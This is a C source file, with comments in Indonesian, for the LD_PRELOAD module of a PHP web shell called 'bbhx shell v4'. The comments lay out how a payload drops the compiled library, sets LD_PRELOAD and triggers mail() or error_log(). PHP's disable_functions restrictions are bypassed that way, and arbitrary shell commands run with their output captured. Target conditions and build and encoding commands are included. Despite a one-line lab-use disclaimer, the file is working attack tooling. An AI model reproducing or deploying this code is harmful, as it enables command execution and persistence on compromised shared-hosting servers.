/*
 * bbhx shell v4 — bypass LD_PRELOAD (.so x86_64 Linux glibc; di-embed gzip+base64 di shell-ldpreload.b64)
 *
 * Dipakai payload kalau semua exec engine (shell_exec/exec/system/passthru/popen/proc_open/pcntl/FFI/COM) mati:
 *   1. payload tulis .so ini ke <tempdir>/.bbhx-<rand>.so
 *   2. putenv LD_PRELOAD=<so>, BBHX_CMD=<command>, BBHX_OUT=<file output>
 *   3. trigger mail() / error_log(..., 1, ...) → PHP spawn child (sendmail_path) → loader muat .so → constructor:
 *      fork → child unset LD_PRELOAD/BBHX_CMD, redirect stdout+stderr ke BBHX_OUT, exec /bin/sh -c "$BBHX_CMD"
 *      parent waitpid → mail() balik setelah command selesai → payload baca BBHX_OUT
 *
 * Syarat target: Linux x86_64 (glibc), PHP tidak men-disable mail()/error_log(), putenv(), gzuncompress() (zlib),
 *                sendmail_path nunjuk binary yang ada (umum di shared hosting/cPanel).
 * Build (dari WSL/Linux): gcc -shared -fPIC -Os -s -Wl,--build-id=none -o bbhx_preload.so bbhx_preload.c
 *                         gzip -9 -n -c bbhx_preload.so | base64 -w0 > shell-ldpreload.b64
 *
 * Catatan: dipakai cuma buat lab/riset keamanan yang diizinkan. Tujuan asli teknik ini: pulihkan akses admin
 * di server yang disable_functions-nya nyumbat fungsi exec standar (butuh child process yang masih memuat loader).
 */
#define _GNU_SOURCE
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/wait.h>

__attribute__((constructor)) static void bbhx_init(void) {
    const char *cmd = getenv("BBHX_CMD");
    const char *out = getenv("BBHX_OUT");
    if (!cmd || !*cmd || getenv("BBHX_DONE")) return;
    pid_t p = fork();
    if (p != 0) { if (p > 0) waitpid(p, 0, 0); return; }
    unsetenv("LD_PRELOAD");
    unsetenv("BBHX_CMD");
    setenv("BBHX_DONE", "1", 1);
    if (out && *out) {
        int fd = open(out, O_WRONLY | O_CREAT | O_TRUNC, 0600);
        if (fd >= 0) { dup2(fd, 1); dup2(fd, 2); if (fd > 2) close(fd); }
    }
    execl("/bin/sh", "sh", "-c", cmd, (char *)0);
    _exit(127);
}
